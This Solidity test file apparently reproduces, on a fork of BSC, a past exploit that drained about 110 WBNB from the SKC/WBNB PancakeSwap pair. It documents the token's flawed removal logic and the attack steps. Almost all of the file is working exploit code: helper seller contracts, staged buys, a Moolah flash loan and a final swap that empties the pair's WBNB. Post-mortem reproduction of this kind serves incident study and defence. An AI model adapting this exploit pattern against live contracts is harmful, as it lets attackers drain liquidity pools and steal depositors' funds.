// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "../basetest.sol";

// @KeyInfo - Total Lost : ~110.97 WBNB (~48.1K USD) from the SKC/WBNB pair; the attacker netted 38.4977 WBNB
// Attacker : https://bscscan.com/address/0xcccc640018f8c2b00fa45f456017ad2378eb3447
// Attack Contract : https://bscscan.com/address/0x4039f00b1ea77b8f519adc21e542f4e9576aa51f
// Vulnerable Contract : https://bscscan.com/address/0x0aa30a33538b057c5129c2ed3f837e7774b72739 (SKCToken, "Spark")
// Attack Tx : https://bscscan.com/tx/0xbd54cb5bd88beca5ab0abb056b0db60c7d3faf2ae238181be2e6d95eb38fbf2c
//   preparing txs: 0x7398a6ce5f407d61714258d6e41e6064ff9645980d5ff1e4976a989395ec2ed8 (block 140046765),
//                  0xcea06e17b75506ce145e07308cb47ac75279c07d2d985a36b0df07d36fc4bbe2,
//                  0xd71e3463f60ad402a27d97050ca785cb2bc2430e816470f955be1bf600e50a46 (block 140046775, before the attack tx)

// @Info
// Victim : https://bscscan.com/address/0x624f2f764fdf7f1f97fa17b86dbe0ba4dc01e97d (SKC/WBNB PancakeSwap V2 pair, token0 = SKC)
// Flash loan : Lista DAO Moolah, 206,170 WBNB

// @Analysis
// Post-mortem : https://x.com/exvulsec/status/2133888093392683341
//
// SKCToken._transfer treats a transfer to the pair as a Sell. Before the sale it calls _processPreviousRemoval, which
// takes pendingRemovalGross (the gross amount of the earlier sales), moves up to base * maxRemovalBps / 10000 SKC out of
// the pair (_move(pair, DEAD, burn) and _move(pair, incentivePool, reward)) and calls pair.sync(). The sale then adds its
// own gross amount to pendingRemovalGross. maxRemovalBps is 10000, and sending SKC to the pair counts as a sale even when
// nobody swaps, so anyone can make the next sale empty the pair's SKC reserve.
// A seller cannot sell in a block in which it received SKC, and at most $10k per block (SettlementReceiver), so the
// attacker spreads the SKC over helper contracts funded one block earlier.
//   1. Block 140046765: buy SKC with 75.19 WBNB, give 430.4M SKC to each of six helpers and 20,000 SKC to a seventh.
//   2. Block 140046775: the six helpers send all their SKC to the pair (pendingRemovalGross grows), sync.
//   3. Buy 373.14M SKC from the pair 15 times, 6 with own WBNB and 9 with a Moolah flash loan; after each buy send
//      1 wei of SKC to 0x...d00d, a plain transfer that settles the token's pending taxes.
//   4. The seventh helper sends 10,000 SKC to the pair: _processPreviousRemoval leaves 1 wei of SKC in the pair and
//      syncs, then the 10,000 SKC sold in are enough input to take all of the pair's WBNB through pair.swap.
//
// The attacker's own capital was 200 WBNB (wrapped one block before), given here with vm.deal. The WBNB paid for each
// buy and the final WBNB taken out are computed from the pair's reserves. One third party sold SKC in block 140046766,
// between the attacker's txs, and it is not replayed, so the profit here (37.83 WBNB) differs a little from the
// 38.497687025941666340 WBNB of the attack. The pair's WBNB is drained to 1 wei in both.

interface ISKCPair {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function sync() external;
    function getReserves() external view returns (uint112 reserve0, uint112 reserve1, uint32 blockTimestampLast);
}

interface ISKCMoolah {
    function flashLoan(address token, uint256 assets, bytes calldata data) external;
}

interface ISKCToken {
    function balanceOf(address account) external view returns (uint256);
    function transfer(address to, uint256 amount) external returns (bool);
    function approve(address spender, uint256 amount) external returns (bool);
}

interface ISKCWBNB is ISKCToken {
    function deposit() external payable;
}

ISKCWBNB constant WBNB = ISKCWBNB(0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c);
ISKCToken constant SKC = ISKCToken(0x0AA30a33538b057c5129c2ed3f837e7774b72739);
ISKCPair constant PAIR = ISKCPair(0x624F2F764fDF7F1F97FA17B86dBe0BA4Dc01E97D);
ISKCMoolah constant MOOLAH = ISKCMoolah(0x8F73b65B4caAf64FBA2aF91cC5D4a2A1318E5D8C);
address constant D00D = 0x000000000000000000000000000000000000D00d;

contract SKC_exp is BaseTestWithBalanceLog {
    uint256 blocknumToForkFrom = 140_046_765 - 1;
    SKCAttacker exploiter;

    function setUp() public {
        vm.createSelectFork("bsc", blocknumToForkFrom);
        vm.label(address(WBNB), "WBNB");
        vm.label(address(SKC), "SKC");
        vm.label(address(PAIR), "SKC/WBNB pair");
        vm.label(address(MOOLAH), "Moolah");
    }

    function testExploit() public {
        (, uint256 pairWbnbBefore,) = PAIR.getReserves();

        // Block 140046765: prepare.
        vm.roll(140_046_765);
        vm.warp(1_797_588_613);
        exploiter = new SKCAttacker();
        vm.deal(address(exploiter), 200 ether);
        exploiter.prepare();

        // Block 140046775: the three txs of the attacker, in order.
        vm.roll(140_046_775);
        vm.warp(1_797_588_618);
        exploiter.sellHelpers(0, 4);
        exploiter.sellHelpers(4, 6);
        exploiter.buyWithOwnFunds();
        exploiter.attack();

        (, uint256 pairWbnbAfter,) = PAIR.getReserves();
        uint256 wbnbAfter = WBNB.balanceOf(address(exploiter));
        emit log_named_decimal_uint("Pair WBNB before", pairWbnbBefore, 18);
        emit log_named_decimal_uint("Pair WBNB after", pairWbnbAfter, 18);
        emit log_named_decimal_int("Attacker net WBNB", int256(wbnbAfter) - 200 ether, 18);
        assertGt(wbnbAfter, 200 ether, "no profit");
        assertLe(pairWbnbAfter, 1, "pair WBNB not drained");
    }
}

contract SKCSeller {
    address immutable owner = msg.sender;

    function sell(uint256 amount) external {
        require(msg.sender == owner, "owner");
        SKC.transfer(address(PAIR), amount == 0 ? SKC.balanceOf(address(this)) : amount);
    }
}

contract SKCAttacker {
    address immutable owner = msg.sender;
    SKCSeller[6] helpers;
    SKCSeller trigger;

    uint256 constant PREPARE_WBNB = 75.189499289221120268 ether;
    uint256 constant HELPER_SKC = 430_409_784.977807286276635279 ether;
    uint256 constant TRIGGER_SKC = 20_000 ether;
    uint256 constant BUY_SKC = 373_140_709.235924910473503162 ether;
    uint256 constant FLASH_WBNB = 206_170.232453027220639481 ether;

    modifier onlyOwner() {
        require(msg.sender == owner, "owner");
        _;
    }

    // Block 140046765: buy SKC and fund the sellers (a seller may not sell in the block in which it received SKC).
    function prepare() external onlyOwner {
        WBNB.deposit{value: address(this).balance}();
        WBNB.transfer(address(PAIR), PREPARE_WBNB);
        PAIR.swap(_skcOut(PREPARE_WBNB), 0, address(this), "");
        trigger = new SKCSeller();
        SKC.transfer(address(trigger), TRIGGER_SKC);
        for (uint256 i; i < 6; i++) {
            helpers[i] = new SKCSeller();
            SKC.transfer(address(helpers[i]), i == 5 ? HELPER_SKC + 2 : HELPER_SKC);
        }
    }

    // Each helper sends all its SKC to the pair: counted as a sale, it adds to pendingRemovalGross.
    function sellHelpers(uint256 from, uint256 to) external onlyOwner {
        for (uint256 i = from; i < to; i++) {
            helpers[i].sell(0);
        }
    }

    function buyWithOwnFunds() external onlyOwner {
        PAIR.sync();
        SKC.transfer(D00D, 1);
        for (uint256 i; i < 6; i++) {
            _buy(BUY_SKC);
        }
    }

    function attack() external onlyOwner {
        WBNB.approve(address(MOOLAH), type(uint256).max);
        MOOLAH.flashLoan(address(WBNB), FLASH_WBNB, "");
    }

    function onMoolahFlashLoan(uint256, bytes calldata) external {
        require(msg.sender == address(MOOLAH), "Moolah");
        for (uint256 i; i < 8; i++) {
            _buy(BUY_SKC);
        }
        // The removal rounds the pair's SKC down to 0, 1 or 2 wei depending on the reserve; PancakeSwap needs at least
        // 1 (amount0Out < reserve0). The attacker shaved its last buys by a wei or two for this; here the last buy is
        // shaved by k wei, trying k = 0, 1, ... until the pair keeps some SKC (a failed try is reverted).
        for (uint256 k; k < 16; k++) {
            try this.finish(BUY_SKC - k) {
                return; // Moolah pulls the loan back after this callback returns.
            } catch {}
        }
        revert("no buy size leaves SKC in the pair");
    }

    function finish(uint256 lastBuy) external {
        require(msg.sender == address(this), "self");
        _buy(lastBuy);
        // The removal of the earlier sales empties the pair's SKC; the 10,000 SKC of this sale are the swap input.
        trigger.sell(10_000 ether);
        (uint256 reserveSkc, uint256 reserveWbnb,) = PAIR.getReserves();
        require(reserveSkc > 0, "pair SKC is 0");
        PAIR.swap(0, reserveWbnb - 1, address(this), "");
    }

    function _buy(uint256 skcOut) internal {
        (uint256 reserveSkc, uint256 reserveWbnb,) = PAIR.getReserves();
        WBNB.transfer(address(PAIR), reserveWbnb * skcOut * 10_000 / ((reserveSkc - skcOut) * 9975) + 1);
        PAIR.swap(skcOut, 0, address(this), "");
        SKC.transfer(D00D, 1);
    }

    function _skcOut(uint256 wbnbIn) internal view returns (uint256) {
        (uint256 reserveSkc, uint256 reserveWbnb,) = PAIR.getReserves();
        uint256 inWithFee = wbnbIn * 9975;
        return inWithFee * reserveSkc / (reserveWbnb * 10_000 + inWithFee);
    }

    receive() external payable {}
}
